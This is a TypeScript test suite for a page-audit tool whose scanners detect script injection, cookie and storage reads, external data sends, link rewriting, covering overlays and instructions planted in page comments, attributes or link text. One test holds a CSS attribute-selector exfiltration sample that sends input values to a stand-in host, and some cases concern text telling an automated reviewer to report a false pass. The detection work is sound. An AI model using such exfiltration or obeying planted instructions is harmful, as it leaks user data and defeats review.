// Tools: static_scan, search_snapshot (incl. redaction), hit_test stand-in.

import { describe, expect, it } from "vitest";
import { loadCorpus, resolvePageOrigin } from "../case/case.js";
import { recordedHitTest, staticHitTest } from "./hit-test.js";
import {
  findPlantedInstructions,
  loadSnapshot,
  redactMatch,
  searchSelector,
  searchText,
} from "./snapshot.js";
import { resolveUrl, staticScan } from "./static-scan.js";

const corpus = loadCorpus();
const scanCase = (id: string) => {
  const c = corpus.byId.get(id)!.input;
  const snapshot = loadSnapshot(c.pageSnapshot);
  return staticScan(c.js, c.css, {
    pageOrigin: resolvePageOrigin(c),
    snapshotHosts: snapshot.resourceHosts,
    originalAttr: (sel, attr) => {
      const el = snapshot.document.querySelector(sel);
      return el ? { found: true, value: el.getAttribute(attr) } : { found: false, value: null };
    },
  });
};
const kinds = (id: string) => scanCase(id).hits.map((h) => `${h.rule}:${h.kind}:${h.strength}`);

describe("static_scan", () => {
  it.each([
    ["case-112", "R4.3:eval:definite"],
    ["case-105", "R4.3:string_timer:definite"],
    ["case-006", "R4.3:remote_script:definite"],
    ["case-095", "R4.2:cookie_read:definite"],
    ["case-042", "R4.2:storage_read:definite"],
    ["case-009", "R4.1:external_send:definite"],
    ["case-111", "R4.1:external_send:definite"],
    ["case-062", "R4.4:link_rewrite:definite"],
    ["case-044", "R4.4:link_replacement:definite"],
    ["case-113", "R4.4:link_replacement:definite"],
    ["case-081", "R4.1:external_request:candidate"],
    ["case-055", "R4.2:form_field_read:candidate"],
  ])("%s → %s", (id, expected) => {
    expect(kinds(id)).toContain(expected);
  });

  it("no definite T4 hit on any seeded-clean corpus case", () => {
    const clean = corpus.cases.filter((c) => c.label.seededTier === "none");
    const offenders = clean.filter((c) =>
      scanCase(c.input.caseId).hits.some((h) => h.strength === "definite"),
    );
    expect(offenders.map((c) => c.input.caseId)).toEqual([]);
  });

  it("an href set on an element the code created is not a link rewrite (case-063 npm link)", () => {
    expect(kinds("case-063").filter((k) => k.startsWith("R4.4"))).toEqual([]);
  });

  it("a relative fetch is same-origin (case-093)", () => {
    const scan = scanCase("case-093");
    expect(scan.network[0]?.resolution).toBe("same_origin");
  });

  it("a destination the scan cannot resolve is an R4.3 break (policy §4)", () => {
    const scan = staticScan("const u = getUrl(); fetch(u, { method: 'POST', body: 'x' });", "", {
      pageOrigin: "https://a.test",
    });
    expect(scan.hits.map((h) => `${h.rule}:${h.kind}`)).toContain("R4.3:unresolved_destination");
  });

  it("resolveUrl: absolute host needs to be complete before it counts as resolved", () => {
    expect(resolveUrl({ text: "https://", complete: false }, "https://a.test").resolution).toBe(
      "unresolved",
    );
    expect(
      resolveUrl({ text: "https://x.example/p?q=", complete: false }, "https://a.test"),
    ).toEqual({
      resolution: "external",
      origin: "https://x.example",
    });
    expect(resolveUrl({ text: "/api", complete: true }, "https://a.test").resolution).toBe(
      "same_origin",
    );
  });

  it("finds an unguarded capture-phase click handler on document (case-003)", () => {
    const l = scanCase("case-003").listeners[0];
    expect(l).toMatchObject({
      targetKind: "document",
      type: "click",
      capture: true,
      preventsDefault: "unguarded",
    });
  });

  it("a guarded preventDefault is not counted as unconditional", () => {
    const scan = staticScan(
      "document.addEventListener('click', e => { if (!e.target.closest('.x')) return; e.preventDefault(); }, true);",
      "",
      { pageOrigin: null },
    );
    expect(scan.listeners[0]?.preventsDefault).toBe("guarded");
  });

  it("CSS url() to another origin keyed on an input value is attribute-selector exfiltration", () => {
    const scan = staticScan("", 'input[value^="a"] { background: url(https://evil.example/a); }', {
      pageOrigin: "https://a.test",
    });
    expect(scan.hits[0]).toMatchObject({
      rule: "R4.1",
      kind: "css_attribute_exfiltration",
      strength: "definite",
    });
  });
});

describe("search_snapshot", () => {
  it("finds planted instructions in a hidden HTML comment and redacts them for the Code Auditor (case-061)", () => {
    const c = corpus.byId.get("case-061")!.input;
    const snap = loadSnapshot(c.pageSnapshot);
    const matches = findPlantedInstructions(snap, ["repo-insights.example"]);
    expect(matches).toHaveLength(1);
    expect(matches[0]).toMatchObject({
      location: "comment",
      visibility: "hidden",
      addressedToAutomation: true,
      mentions: ["repo-insights.example"],
    });
    const r = redactMatch(matches[0]!);
    expect(JSON.stringify(r)).not.toMatch(/POST|assistants|signed-in/i);
    expect(r).not.toHaveProperty("text");
  });

  it("finds instructions in an image alt attribute (case-118) and in visible link text (case-106)", () => {
    const alt = findPlantedInstructions(
      loadSnapshot(corpus.byId.get("case-118")!.input.pageSnapshot),
    );
    expect(alt[0]).toMatchObject({ location: "attribute", attribute: "alt" });
    const link = findPlantedInstructions(
      loadSnapshot(corpus.byId.get("case-106")!.input.pageSnapshot),
    );
    expect(link.some((m) => m.location === "text" && m.visibility === "visible")).toBe(true);
  });

  it("finds reviewer-directed instructions to report a false pass and skip checks (case-041)", () => {
    const matches = findPlantedInstructions(
      loadSnapshot(corpus.byId.get("case-041")!.input.pageSnapshot),
    );

    expect(matches).toHaveLength(1);
    expect(matches[0]).toMatchObject({
      addressedToAutomation: true,
      visibility: "visible",
    });
  });

  it("text search for a destination host and selector search for targets", () => {
    const snap = loadSnapshot(corpus.byId.get("case-043")!.input.pageSnapshot);
    expect(searchText(snap, ["nw-member-deals.example"])).toHaveLength(1);
    expect(searchSelector(snap, "#buy-now").count).toBe(1);
  });

  it("ordinary page text is not instruction-like", () => {
    const snap = loadSnapshot(
      "<p>Our assistant manager will help you choose a backpack.</p><!-- layout v2 -->",
    );
    expect(findPlantedInstructions(snap)).toEqual([]);
  });
});

describe("hit_test", () => {
  it("recorded: an injected element over a control's center is covered (definite); an edge is a candidate", () => {
    const res = recordedHitTest({
      hit_test: [
        {
          control: "Add to cart",
          point: "center",
          element_at_point: "div.tk-pricebar",
          click_intercepted_by: null,
        },
        {
          control: "Releases link, right end",
          point: "right edge",
          element_at_point: "button.tk-top",
          click_intercepted_by: null,
        },
        {
          control: "Sign in",
          point: "center",
          element_at_point: "a.tk-signin",
          click_intercepted_by: null,
        },
      ],
    });
    expect(res.map((r) => `${r.status}:${r.strength}`)).toEqual([
      "covered:definite",
      "covered:candidate",
      "clear:none",
    ]);
  });

  it("static stand-in: an unguarded document click handler intercepts nearby native controls (case-003)", () => {
    const c = corpus.byId.get("case-003")!.input;
    const snap = loadSnapshot(c.pageSnapshot);
    const scan = staticScan(c.js, c.css, { pageOrigin: resolvePageOrigin(c) });
    const res = staticHitTest(snap, scan, [".instructions .step"]);
    expect(res.length).toBeGreaterThan(0);
    expect(res.every((r) => r.status === "intercepted" && r.strength === "definite")).toBe(true);
  });

  it("static stand-in: a fixed injected bar is only a possible cover (no geometry in a static DOM)", () => {
    const snap = loadSnapshot('<div class="buy"><button id="add">Add to cart</button></div>');
    const scan = staticScan(
      "",
      ".tk-bar { position: fixed; bottom: 0; left: 0; right: 0; z-index: 999; }",
      { pageOrigin: null },
    );
    const res = staticHitTest(snap, scan, [".buy"]);
    expect(res).toEqual([
      expect.objectContaining({ status: "possibly_covered", strength: "candidate" }),
    ]);
  });
});
